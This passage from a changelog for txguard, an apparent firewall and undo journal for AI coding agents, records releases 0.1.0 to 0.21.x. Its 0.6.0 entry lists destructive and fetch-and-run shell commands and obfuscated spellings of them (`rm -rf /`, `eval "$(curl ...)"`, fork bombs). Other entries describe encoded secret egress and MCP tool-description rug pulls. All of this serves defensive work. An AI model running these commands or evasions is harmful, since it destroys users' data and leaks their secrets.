the hash chain so `doctor` reported tampering that never happened
(reproduced with 8 concurrent writers: chain broke every trial).
A prune rewrite racing an append could also drop the appended
entry. Appends and prune now hold a cross-process lock file in the
journal root (`fcntl.flock` on POSIX, `msvcrt.locking` on Windows)
for the append/rewrite only, and each append is flushed and fsynced
before the lock is released. Snapshotting still overlaps.

- 232 tests (2 new: 8 writers x 25 appends keep one chain;
  prune rewrites racing appends lose no entries); bench unchanged
  24/24, 0/60 benign.

## 0.21.4 - 2026-12-18

Extra arguments are rejected instead of silently ignored.
`demo x`, `bench --bogus`, `--version x`, `-h nope`, and
`help undo x` used to run or print as if the extra argument
had taken effect; they now exit 2 naming the unknown argument,
before anything runs. `--help undo` (topic form) still works.
The one deliberate exception is `hook pre/post`: extra args
stay tolerated there, because the recorder must never block
the agent and a hook harness appending its own args must not
turn into a failing, tool-blocking hook.

- 230 tests (2 new); bench unchanged 24/24, 0/60 benign.

## 0.21.3 - 2026-12-18

Flag values are validated before anything acts. `prune
--older-than-days` with a negative or NaN age put the cutoff in
the future and dropped every journal entry, fresh ones included;
it now exits 2, and `Journal.prune` raises `ValueError` for a
negative or non-finite age so library callers get the same
guard. `uninstall --settings` with no path silently fell
through and could still purge the journal with the hooks wired;
it now exits 2 before touching anything, matching `doctor`.
`log --session` with no value listed every session instead of
erroring, and `hooks-config --bogus` treated the flag as a
binary name; both now exit 2.

- 228 tests (3 new); bench unchanged 24/24, 0/60 benign.

## 0.21.2 - 2026-12-18

Help and version now behave the way a first-time user expects on
every surface. `txguard --version` (or `-V`) prints the version,
`txguard help [subcommand]` prints usage, and every subcommand
accepts `-h`/`--help` and prints help instead of acting: before
this, `undo --help` tried to undo an entry named `--help`,
`demo --help` ran the demo, and `hooks-config --help` treated the
flag as a binary name. For `mcp-proxy`, only flags before the
`--` separator are txguard's, so a server command's own `--help`
still reaches the server. Unknown flags to `undo` and `audit`
now exit 2 instead of being read as an entry id or a path.

- 225 tests (4 new); bench unchanged 24/24, 0/60 benign.

## 0.21.1 - 2026-12-18

Runnable library quickstart: `examples/guard_quickstart.py` creates a
temp workspace, writes two files inside a Guard transaction, rolls the
transaction back, and prints the before/after state hash match. It runs
from a clean clone with `python3 examples/guard_quickstart.py`, no
install, network, or API keys, in under 60 lines, and the README
quickstart links it. A test runs the example as a subprocess without
PYTHONPATH so it cannot drift from the library API silently.

- 221 tests (1 new); bench unchanged 24/24, 0/60 benign.

## 0.21.0 - 2026-12-18

`txguard doctor --json` and a documented exit-code contract, so CI
or a cron job can watch journal health without parsing prose.
Doctor exits 0 when healthy and 2 on any finding or a bad
argument. The JSON report is one object: per-check pass/fail/skip
(journal location, existence, root and log permissions, pending
age, hash chain, hook wiring) with details, the findings list,
entry/blob/pending counts, and the first broken hash-chain line
plus its reason when the chain is broken. Checks that cannot run
(no journal yet, no --settings, POSIX modes off POSIX) report
skip, not pass. A bad argument exits 2 with the message on stderr
and no JSON; `--settings` without a path is now that error
instead of silently skipping the wiring check. Human output and
finding messages are unchanged.

- 220 tests (4 new); bench unchanged 24/24, 0/60 benign.

## 0.20.0 - 2026-12-18

`txguard log --json` for scripts that list recorded actions
without parsing prose. It emits one JSON array of entries (id,
session, timestamp, tool, cwd, recorder mode, truncated and
undone state, plus per-change path, kind, before/after hashes
and modes), works with `--session` and `--limit`, and prints
`[]` for an empty journal. The output is an allowlist view of
the journal record: blob ids and stored xattr values stay out,
and raw tool inputs are never in the journal to begin with.
`--limit` now rejects zero, negative, and non-numeric values
with exit 2 instead of a traceback or, for 0, the whole journal.

- 216 tests (3 new); bench unchanged 24/24, 0/60 benign.

## 0.19.1 - 2026-12-18

Trust-doc correction, no behavior change. docs/TRUST.md claimed the
only subprocess txguard starts is the downstream MCP server. That
was wrong: the built-in shell tool runs the agent's command and the
optional git journal backend runs git plumbing. TRUST.md now lists
every subprocess call site with what runs and which environment it
inherits, names the three user-configured ways anything can reach
the network (shell command, downstream MCP server, remote Postgres
DSN via your driver), and states the only env var txguard reads is
TXGUARD_HOME. A new TestTrustInventory guard AST-scans the package
and fails if a subprocess site, network import, dynamic import, or
env read appears that the doc does not name, so the inventory
cannot silently drift again.

- 213 tests (3 new); bench unchanged 24/24, 0/60 benign.

## 0.19.0 - 2026-12-18

Large and sparse files are streamed or capped on every surface,
closing a recorder-killing hole: the hook snapshot read the whole
file into memory before applying its 2 MB oversize check, so a
400 MB sparse file added ~382 MB of RSS and a multi-GB one would
OOM the hook, which fails open and journals nothing.

- Hook recorder: one streaming pass hashes the file and keeps
  bytes only while they fit the 2 MB cap; symlink-target hashes,
  manifest blob stores, and undo blob reads are capped reads, so
  a file growing past the cap mid-read (or a tampered oversize
  blob) is never loaded whole. Oversize semantics unchanged:
  hashed, not stored, undo says so.
- Guard transactions: `state_hash` streams file bytes. The memory
  backend journals a file over 16 MB as size + SHA-256
  (`MEMORY_SNAPSHOT_MAX_BYTES`) for prior, after-image, and
  current state alike: a created sparse file still rolls back
  clean, a small prior still restores over a sparse after-image,
  a concurrent sparse edit is preserved, and a prior file over
  the cap is named not-undoable at rollback instead of being
  loaded whole. Metadata-only undo of an over-cap file still
  works in place. The git backend has no cap.
- Git backend: restore streams the blob to disk, the hardlink
  sibling check compares streamed SHA-256 instead of loading the
  prior blob, and `diff` reports difference without loading
  either side past 2 MB. `fs_write`/`fs_delete` dry-run diffs no
  longer load the file to count or diff it.
- 210 tests (9 new); bench unchanged 24/24, 0/60 benign.

## 0.18.0 - 2026-12-18

mtime and `user.*` extended attributes are journaled state on
every surface, closing a false-clean hole: stripping an xattr and
touching mtime with no byte/mode change recorded zero changes,
and an edit with mtime reset to hide it undid bytes while leaving
the stripped xattr and forged timestamp behind.

- Hook recorder: snapshots carry mtime (files, links, special
  files; a symlink also records its target's mtime, so a touch
  through a link is recorded and named not undoable like a
  write-through) and `user.*` xattrs (directories journal xattrs
  only: contents churn directory mtime on every create/delete).
  Metadata-only undo restores in place, preserving the inode, so
  oversize and hardlinked files undo there too. A later human
  touch/xattr edit is a conflict, same rule as a later human
  chmod. Xattr values over 64 KiB per path are detected by digest
  but not stored; undo names them not-undoable. Legacy entries
  without the meta fields still undo. An identical-byte rewrite
  is now a recorded mtime change.
- Guard transactions: mtime + xattr digest are in `state_hash`
  and the concurrent-change manifest, snapshots carry prior meta,
  and rollback restores it. Metadata-only divergence never
  conflicts (the existing chmod asymmetry, extended): a human
  restoring prior bytes or touching after the transaction gets
  prior meta restored, not a conflict; an untouched file's
  xattr strip is a concurrent conflict, preserved and reported.
  Git backend: `GitSnapshot` gains `mtime_ns`, `xattrs`,
  `xattrs_digest`, and `xattrs_oversize` with the same rules;
  `matches(include_mode=False)` stays bytes-only.
- Not journaled, documented: atime (reads update it), ctime
  (cannot be set), directory mtime, and
  `security.*`/`system.*`/`trusted.*` xattrs (capabilities, ACLs,
  labels need privilege to restore). Xattrs are Linux-only
  (`os.listxattr`); elsewhere mtime still journals, except
  symlink mtime on Windows, where a link cannot be utime-d.
- 201 tests (13 new); bench unchanged 24/24, 0/60 benign.

## 0.17.0 - 2026-12-18

Hardlinks and special files are journaled state on every surface,
closing two false-clean undos: planting a FIFO undid clean with the
FIFO still there (deleting one was misreported as oversize), and
editing through a hardlink to a file outside the workspace undid
clean while the outside file stayed modified and the link was
silently broken. Planting that hardlink also copied the outside
file's bytes into the journal blobs.

- Hook recorder: snapshots carry special-file kind + mode and, for
  regular files, link count + an opaque inode identity. Undo
  removes a planted FIFO, recreates a deleted one with its mode,
  restores either side of a file/FIFO swap, and names sockets and
  device nodes as not-undoable conflicts. Deleting one link of an
  in-workspace pair relinks the survivor; editing a pair restores
  in place so both links see the prior bytes; a link added or
  removed outside the journal is an explicit conflict. Before-image
  blobs are stored for multiply-linked files only when every link
  is inside the workspace manifest, and after-images store no
  blobs at all, so a planted hardlink to an outside secret copies
  nothing into the journal. Legacy entries without the new fields
  still undo.
- Guard transactions: special files are in `state_hash` (kind +
  mode, never read) and the concurrent-change manifest, link count
  is hashed, `fs_read`/`fs_write` refuse special files instead of
  blocking on a FIFO, a deleted hardlink relinks to a surviving
  workspace sibling, and a deleted link to an outside file is a
  named conflict. Git backend: `GitSnapshot` gains `special`,
  `nlink`, and `link_id` with the same rules.
- 188 tests (17 new); bench unchanged 24/24, 0/60 benign.

## 0.16.0 - 2026-12-18

Directories are journaled state on every surface, closing a silent
hole: creating, removing, or chmod-ing an empty directory recorded
zero changes in the hook journal and hash-matched in a Guard
transaction, a file swapped for a directory could not undo, and a
directory swapped for a file undid to nothing.

- Hook recorder: manifest mode lists real subdirectories, target
  mode journals in-workspace ancestor directories (parents a Write
  creates implicitly), and snapshots carry existence + POSIX mode.
  Undo restores a removed directory with its mode, removes a
  created directory only when empty, and restores either side of a
  file/directory swap. Contents a human added inside a directory
  the agent created are a conflict, never a recursive delete; a
  later human chmod is a conflict. Legacy entries without the
  directory fields still undo.
- Guard transactions: directories are in `state_hash` and the
  concurrent-change manifest, ancestor directories a write creates
  are journaled so rollback removes them, and a concurrent human
  mkdir is preserved and reported. Git backend: `GitSnapshot` gains
  a `directory` field with the same empty-only removal rule.
- Shell-tool directory changes inside a Guard transaction are now
  hash-visible; shell stays non-rollbackable, as documented.
- 171 tests (15 new); bench unchanged 24/24, 0/60 benign.

## 0.15.0 - 2026-12-18

Guard transactions and the git journal backend now treat a symlink
as its own state, matching the hook recorder. Before this, the
transaction layer followed links: retargeting a link to a
same-content file and planting a dangling link were invisible to
`state_hash`, editing a target outside the workspace changed the
workspace hash, `fs_delete` on a link deleted its target, and the
git backend snapshot a link as its target's bytes.

- `state_hash` and the concurrent-change manifest record the link
  target text, never followed. An in-workspace target is hashed as
  its own entry; an outside target is not workspace state.
- Snapshots and after-images journal the link itself. A write
  through a link also journals the in-workspace target as its own
  file, so rollback undoes the byte change and keeps the link,
  including a dangling link whose target the write created.
  `fs_delete` removes the link, not the target. Rollback never
  writes prior bytes through a planted link, and a concurrent
  retarget is preserved and reported as a conflict.
- Git backend: `GitSnapshot` gains a `symlink` field; links restore
  as links and target bytes are not copied into the object store.
- 156 tests (8 new); bench unchanged 24/24, 0/60 benign.

## 0.14.0 - 2026-12-18

Symlinks are journaled state in the hook recorder, closing a silent
hole: planting a symlink, retargeting one, or writing through one
to a file outside the workspace recorded no change at all, and a
symlink replaced by a regular file undid by deleting the file
instead of restoring the link.

- Snapshots record the link target plus a hash of the target bytes
  (regular-file targets within the 2 MB cap). Target bytes are
  never stored as blobs, so journaling a link to a secret file does
  not copy the secret into the journal.
- Manifest mode includes symlinked files and directories (recorded
  as links, never descended). Undo restores the prior link or file
  in both swap directions, removes a planted link, and treats a
  human retarget after the agent ran as a conflict. Legacy entries
  without `after_symlink` still undo.
- A write through a link is recorded with before/after target
  hashes and reported on undo as not undoable, never silently
  passed. Mode-only undo no longer chmods through a symlink.
- 148 tests (5 new); bench unchanged 24/24, 0/60 benign.

## 0.13.0 - 2026-12-18

Permission mode is journaled state on POSIX, closing a silent hole:
an agent `chmod 777` with no byte change was invisible to every
surface (hook journal recorded no change, rollback restored bytes
and left the mode, state hash still matched).

- Hook journal: snapshots carry `mode`; mode-only changes record an
  entry, undo restores the mode (including for deleted and oversize
  files), and a human `chmod` after the tool ran is a conflict.
  Legacy entries without `after_mode` still undo.
- Memory and git backends: full mode restored with bytes; git
  snapshots carry the mode next to the blob id. Mode is part of
  `state_hash()` and the concurrent-change fingerprint.
- Documented asymmetry: in a `Guard` transaction a mode-only
  divergence is not a conflict (agent chmod after its last write
  must be undoable), so a human chmod-only change in that window is
  overwritten; human bytes are always preserved.
- 143 tests (6 new); bench unchanged 24/24, 0/60 benign.

## 0.12.1 - 2026-12-17

Property-test fix: tree-state keys are now POSIX-normalized, so the
concurrent-human-edit property passes on Windows (path separators
made the initial-tree comparison fail there; product code was not
involved). CI matrix green including Windows 3.10/3.13.

## 0.12.0 - 2026-12-17

Rollback property tests, the last pre-launch due-diligence item.
Seeded, deterministic, stdlib-only (`tests/test_rollback_properties.py`),
so a failure reproduces from its seed:

- 60 random workspaces x 12 agent steps (target-mode and
  manifest-mode entries; creates, modifies, deletes; binary, empty,
  nested, and space-named files): undoing in reverse order restores
  the byte-identical tree before each step and the initial tree at
  the end, hash chain intact.
- 100 concurrent-human-edit cases (overwrite, delete, truncate to
  empty): undo always reports exactly one conflict, human bytes are
  never clobbered, other paths still restore, the entry is not
  marked undone, and a later forced undo restores the initial tree.
- 30 random SQLite insert/delete transactions: rollback is
  hash-identical with the exact initial rows back.

137 tests total (2 live Postgres tests skip without a server);
bench unchanged at 24/24 blocked, 0/60 benign false blocks.

## 0.11.0 - 2026-12-17

Postgres adapter, the last roadmap item. Same snapshot + compensating
row-level restore semantics as SQLite, on a real Postgres, without
giving up stdlib-only: the adapter speaks DB-API 2.0 and takes your
driver's connection (psycopg 3 or psycopg2), or a DSN string resolved
lazily through whichever driver is installed.

- `PostgresAdapter(conn_or_dsn, schema="public")`: identifiers must
  match `[A-Za-z_][A-Za-z0-9_]*`, values always bound `%s` parameters.
  Commits after every mutation so concurrent human writes are visible
  at rollback; a failed statement rolls back instead of leaving an
  aborted transaction poisoning later calls.
- Drop-undo recreates the table from captured column name/type/
  length/precision, NOT NULL, defaults, and primary key, then
  restores rows. Honest limits in README/module doc: indexes, FKs,
  check constraints, triggers, RLS, and grants are not restored;
  sequences are not rewound.
- Tested two ways: 8 shim tests (sqlite-backed DB-API double answering
  information_schema from PRAGMA data) run everywhere, and 2 live
  tests run in CI against a postgres:16 service container
  (`TXGUARD_TEST_PG_DSN`), covering insert + delete + drop rollback
  hash-identical and concurrent-human-row preservation on a real
  server.
- Fix: git journal snapshots now hash with `--no-filters`. Without
  it, `core.autocrlf=true` (Windows Git default) made hash-object
  snapshot a CRLF file as its LF normalization, so rollback restored
  different bytes and the Windows CI jobs failed. Exact bytes are
  now journaled on every platform; dedupe against a committed blob
  applies when the committed bytes match the working tree exactly.
- 134 unit tests (11 new; 2 live Postgres tests skip without a DSN).

## 0.10.0 - 2026-12-17

Git-backed file journal for large workspaces (issue #3). In-memory
snapshots hold prior and after bytes for every touched file; in a
repo, those bytes often already exist in the object store.

- `Guard(root, file_journal="git")` (or a `GitJournal` instance)
  stores file snapshots as git blob objects via `git hash-object -w`
  and restores with `git cat-file`. Committed content deduplicates;
  untracked files snapshot the same way; a missing file snapshots as
  absent, so created files are removed on rollback.
- Nothing user-visible moves: no stash entry, no index write, no
  HEAD or history change. Tests assert HEAD, staged index entries,
  and `git status` are identical after snapshot + rollback, including
  on an unborn branch. Snapshot blobs remain unreachable objects
  until `git gc` prunes them.
- Rollback conflict semantics are identical to the memory backend:
  state is compared by blob id against the agent's after-image, a
  concurrent human edit is preserved and reported, `force=True` is
  the explicit override, and the result is verified by state hash.
  The executable bit is journaled and restored; other permission
  bits are not.
- `GitJournal.diff()` renders a unified diff from a snapshot to the
  current file (binary reported as binary). `.git` internals are now
  excluded from `state_hash()` and concurrent-change manifests, so a
  repo workspace hashes its files, not git's bookkeeping.
- 123 unit tests (7 new).

## 0.9.0 - 2026-12-17

Approval callback for irreversible tools (issue #4). A boolean was
the wrong shape for "send this email": the decision needs the diff.

- `Policy(approval_callback=...)` is called with an
  `ApprovalRequest` (tool, a copy of the arguments, the dry-run diff,
  and the diff's SHA-256) for an irreversible call that passes every
  other rule. True approves that one call; False blocks it with rule
  `irreversible_gated`. Default stays deny.
- Approval never overrides another violation. If secret egress, the
  lethal trifecta, a freeze, or any other rule also fired, the call
  blocks without asking, so a human is never offered the chance to
  approve a leak. Callback exceptions fail closed.
- Audit entries record the approval: identity
  (`Policy(approval_identity=...)`, else the callback's name),
  decision (approved/denied/error), and diff hash. The diff itself
  is not stored. Exported JSONL carries the same record.
- `console_approval()` helper for local agents: prints the diff,
  reads a yes/no, only an explicit y/yes approves; EOF denies.
- 116 unit tests (7 new).

## 0.8.0 - 2026-12-17

Audit log export for incident replay (issue #5). The verdict trail
was in memory only; now it lands on disk.

- `guard.export_audit(path)` writes JSONL, one object per verdict:
  UTC timestamp, tool, verdict, rules, detail, budget counters at
  verdict time. File is created 0600 on POSIX.
- `Guard(audit_path=...)` appends each verdict as it happens. The
  path is refused inside the workspace root, same rule as the
  journal: the recorded agent must not rewrite its own record.
- Secret values never appear: details are scrubbed at record time
  and again at export (raw, base64, hex, reversed, URL-encoded forms
  of every learned secret), with a planted-secret test grepping the
  export. Unknown-tool blocks are now audited too, so replay has no
  silent gap.
- `txguard audit PATH [--json]` summarizes an export: counts by
  verdict and rule, time range, corrupt lines counted rather than
  skipped. `summarize_audit` exported for library use.
- 109 unit tests (7 new).

## 0.7.0 - 2026-12-17

Trust pack: what txguard does with its position in the tool path,
stated verifiably in docs/TRUST.md, with the gaps behind the claims
closed.

- Journal tree is owner-only on POSIX: root/blobs/pending created
  0700, journal/blobs/pending files 0600, existing trees repaired
  best-effort on open. Before-image blobs are plaintext (an edited
  .env included); TRUST.md says so plainly.
- Hash-chained journal records: each record carries the SHA-256 of
  the previous line. `txguard doctor` (new, read-only) verifies the
  chain and names the first broken line, checks perms, blob/pending
  counts, stale pending snapshots, journal-inside-workspace, and
  hook wiring in a settings file; exit 2 on findings. Pre-0.7.0
  records verify as a legacy prefix. Corrupt lines are a doctor
  finding, no longer silently skipped.
- `txguard prune [--older-than-days N] [--dry-run]`: retention cap
  dropping old entries and blobs no surviving record or pending
  snapshot references; pending is never pruned; survivors re-chain.
- `txguard uninstall [--settings PATH] [--purge-journal]`: removes
  txguard hook entries from a settings file with a backup; journal
  kept unless purge is explicit.
- SECURITY.md known-limits rewritten (encoded-secret staleness
  removed; limits now match the README). README repositioned
  flight-recorder-first. CI adds macOS + Windows (Python 3.10 and
  3.13; Linux keeps the full 3.10-3.13 matrix). Release workflow
  drafted disabled pending the PyPI project (trusted publishing +
  artifact attestations, no stored token).
- 102 unit tests (12 new). Bench unchanged: 24/24 blocked, 0/60
  benign false blocks.

## 0.6.0 - 2026-12-17

Shell denylist variants: the substring denylist blocked 13/39
measured spelling variants and false-blocked benign mentions.
Replaced with normalization plus command-position matching.

- Normalization before matching: `$IFS` separators, empty-quote and
  backslash splices (`r''m`, `r\m`), quote-fragment splices
  (`'r'm`, `"cu"rl`), ANSI-C hex/octal quoting (`$'\x72\x6d'`), and
  simple variable assignments (`a=rm; $a -rf /`,
  `x='rm -rf /'; eval $x`).
- Command-position rules: pipelines/segments are split quote-aware,
  wrappers stripped (`sudo`, `env`, `xargs`, `timeout`, `busybox`,
  env assignments), and rules key on the real command and flags.
  `bash -c '...'`, `eval`, and command/process substitution are
  analyzed recursively; anything piped into a shell or interpreter
  blocks, as does executing fetched code
  (`eval "$(curl ...)"`, `bash <(curl ...)`).
- New/expanded rules: split and long `rm` flags, recursive `rm` at
  system roots, `find -delete`/`-exec rm`, interpreter tree-delete
  APIs (`shutil.rmtree`, `fs.rmSync`), `mkfs.*`/`wipefs`/`blkdiscard`,
  `dd of = /dev/...`, redirect onto a block device or system file,
  `poweroff`/`systemctl poweroff`/`init 0`, recursive world-writable
  `chmod` and recursive `chown` at system roots, `git push --force`
  (not `--force-with-lease`), SQL drop via client or stdin, fork
  bombs under any function name.
- Mentions no longer false-block: `echo 'rm -rf / is dangerous'`,
  `grep -rn shutdown docs/`, `grep 'drop table' schema.sql` all run.
  Recursive force delete stays gated wherever it points.
- Measured: shell corpus 55/55 attacks blocked, 0/37 benign
  controls blocked (`tests/test_shell_policy.py`); demo bench grows
  to 24/24 blocked (8 shell variants added), benign false blocks
  still 0/60. `shell_denylist_hits()` is exported for direct use.
- 90 unit tests (4 new). Honest limits in README: script-file
  execution and unnamed interpreter APIs still pass any denylist;
  this is a seatbelt, the journal/undo layer is the second line.

## 0.5.0 - 2026-12-17

MCP stdio proxy (issue #2): pin tool descriptions at connect, enforce
per call, replacing the mock-only MCP story.

- `txguard mcp-proxy [--pins PATH] [--config PATH] [--freeze]
  [--allow-irreversible] [--accept-new-tools] [--max-calls N] --
  <server command...>` sits between an MCP client and a downstream
  server, speaking newline-delimited JSON-RPC 2.0 on both sides.
- First `tools/list` pins SHA-256(name, description, input schema)
  per tool to a pins file outside the workspace (trust on first use,
  recorded). A changed description or schema on reconnect blocks
  calls to that tool (`tool_description_changed`, the rug pull); a
  tool appearing after pins exist blocks as `unpinned_tool` unless
  `--accept-new-tools`. Re-pinning is a deliberate human edit.
- Every `tools/call` runs the Guard verdicts before forwarding:
  freeze, irreversible gating, secret-egress scan (encoded forms of
  secret values learned from earlier results included),
  lethal-trifecta taint, session budget. Blocked calls never reach
  the server; the client gets a JSON-RPC error naming the rules.
  Results update taint and secret learning; a secret-bearing egress
  result is withheld. Unlisted tools fail closed.
- Tool flags from MCP annotations (`readOnlyHint`, `openWorldHint`;
  absent annotations mean mutating) with per-tool JSON config
  overrides. Server-initiated requests and notifications pass
  through; malformed client lines are dropped.
- Guard gained `check_call` / `note_result`, the pre/post halves of
  `call()` for calls executed elsewhere; `call()` now uses them, so
  proxy and Python API verdicts cannot drift.
- Honest limits in docs/MCP-PROXY.md: the proxy cannot undo a
  downstream effect, pinning is trust on first use, taint is per
  session.
- 86 unit tests (10 new integration tests against a real fake MCP
  server subprocess; blocked calls asserted absent downstream),
  demo bench unchanged at 16/16 blocked, 0/60 benign false blocks.

## 0.4.0 - 2026-12-17

Flight recorder: hook pack, journal outside the workspace, log/undo.

- `txguard hook pre|post` consumes Claude Code style hook payloads
  (JSON on stdin; any harness with the same shape works). The pre hook
  snapshots the before-state of the target file for Write/Edit/
  MultiEdit/NotebookEdit, or a bounded workspace manifest for Bash
  and other unscoped tools (skips `.git`/`node_modules`/venvs, caps
  5,000 files and 50 MB of before-images, truncation recorded on the
  entry). The post hook diffs and appends one entry to an append-only
  JSONL journal.
- The journal lives outside the workspace (`~/.local/share/txguard`,
  `TXGUARD_HOME` to override); a journal root inside the workspace is
  refused so the agent cannot delete its own recorder. Raw tool inputs
  are never stored: entries keep tool name, paths, hashes, and
  content-addressed before-image blobs. Hooks never block the agent:
  failures go to stderr and the hook exits 0.
- `txguard log [--session ID]` lists entries with created/modified/
  deleted files. `txguard undo [ID|last] [--force]` restores the
  before-state and refuses to clobber a file that changed again after
  the agent touched it (conflict named, exit 2); `--force` is the
  explicit override. Undone entries stay in the journal, marked.
- `txguard hooks-config` prints the Claude Code settings fragment.
  `Journal`, `UndoReport`, and `hooks_config` are exported for
  programmatic use. Docs: docs/HOOKS.md, including honest limits
  (matched tools only, oversize before-images hashed not stored,
  bytes restored but not permissions/timestamps).
- 76 unit tests (14 new), demo bench unchanged at 16/16 blocked,
  0/60 benign false blocks.

## 0.3.0 - 2026-12-17

Real SQLite adapter (issue #1): the mock DB semantics, on a real file.

- `SQLiteAdapter` (alias `SQLiteDB`) wraps stdlib `sqlite3`: a path,
  `:memory:`, or an existing connection. Guard and Transaction now talk
  to the database only through a small protocol (`get_table`,
  `set_table`, `drop_table`, `insert_row`, `delete_rows`,
  `table_names`, `canonical`) that `MockDB` and `SQLiteAdapter` both
  implement, so firewall rules (freeze, blast radius), dry-run diffs,
  and rollback logic are unchanged between mock and real storage.
- Rollback restore is compensating and row-level: only excess rows are
  deleted and only missing rows inserted, so concurrent human rows
  survive and untouched rows keep their rowids. A dropped table is
  recreated from its exact captured `CREATE TABLE` statement, then its
  rows are restored. Inserting into a missing table creates it with
  inferred columns (an int `id` becomes `INTEGER PRIMARY KEY`);
  rollback of a created table drops it.
- Identifiers must match `[A-Za-z_][A-Za-z0-9_]*` and values are
  always bound parameters: neither can smuggle SQL. Unknown columns
  are rejected, never silently dropped. A database file inside the
  workspace root is excluded from the file hash (its logical state is
  hashed instead), so hash-identical rollback still verifies.
- Fixed a concurrent-drop hole found by the new tests: if a human
  drops a table the agent touched, rollback now preserves the drop and
  reports a conflict instead of resurrecting an empty table.
- Honest limits documented: `AUTOINCREMENT` sequences are not rewound,
  restore writes fire triggers/FK actions on touched rows.
- 62 unit tests (11 new), demo bench unchanged at 16/16 blocked,
  0/60 benign false blocks.

## 0.2.0 - 2026-12-17

Safety sprint: two measured holes from adversarial review, fixed.

- Rollback no longer clobbers concurrent edits. Each transaction now
  captures the after-image of every file and DB table it touches.
  Before restoring an item, rollback compares its current state with
  the agent's after-image; a mismatch means someone else edited it in
  between, so that item is skipped, the human edit is preserved, and
  the conflict is named in the new `RollbackReport.conflicts` list
  with `hash_match` staying False and explained. Previously the human
  edit was overwritten and the report still claimed a hash match.
  Files are all-or-nothing; DB tables merge at row level so concurrent
  rows survive while the agent's row changes are undone. Concurrent
  changes to untouched files and tables are also preserved and
  reported. `rollback(force=True)` is the explicit human override and
  still reports what it overwrote. `RollbackReport.clean` is True only
  when everything restored, nothing conflicted, and the hash verifies.
- Secret-egress scan now detects encodings. Egress arguments and
  results are checked for secret shapes and for concrete secret values
  extracted from earlier tool results (held in memory only, never
  logged), under base64, hex, URL-encoding, reversal, separator
  splitting, and case folding, with up to two decoding layers.
  Previously all six encodings passed the scan. Bench now covers the
  six encoded-egress attacks: 16/16 blocked, benign false blocks
  still 0/60.
- README: honest limits for the scan and for conflict detection, plus
  a maintenance ceiling and no-SLA statement.
- 51 unit tests, including randomized property tests asserting human
  content is always preserved under concurrent edits and normal
  rollback stays hash-identical.

## 0.1.0 - 2026-12-17

First spike release.

- Deterministic tool firewall: lethal-trifecta egress block (private data
  plus untrusted content in one task), tool-description pinning by SHA-256
  (MCP rug-pull detection), secret-egress scan on tool arguments and egress
  results, enforced code freeze, blast-radius cap on DB deletes, shell
  denylist, workspace path confinement, irreversible-action gating.
- Dry-run diff preview for file writes/deletes, DB insert/delete/drop, and
  email, shown before commit and attached to blocked verdicts.
- Snapshot + compensating rollback: files and DB tables are journaled on
  first touch inside a transaction; rollback restores prior state and
  verifies it by hash. Custom tools can register compensating actions.
- Per-task budget kill-switch: tool calls, estimated tokens, cost.
- Built-in tools: filesystem read/write/delete, shell, mock DB
  query/insert/delete/drop, mock HTTP POST, mock web fetch, mock email.
  Mocks never touch the network.
- Simulated-agent demo (Replit-style freeze replay) and a measured bench:
  10/10 attack scenarios blocked, 0/60 benign false blocks.
- 35 unit tests, CI on Python 3.10 to 3.13, stdlib only.
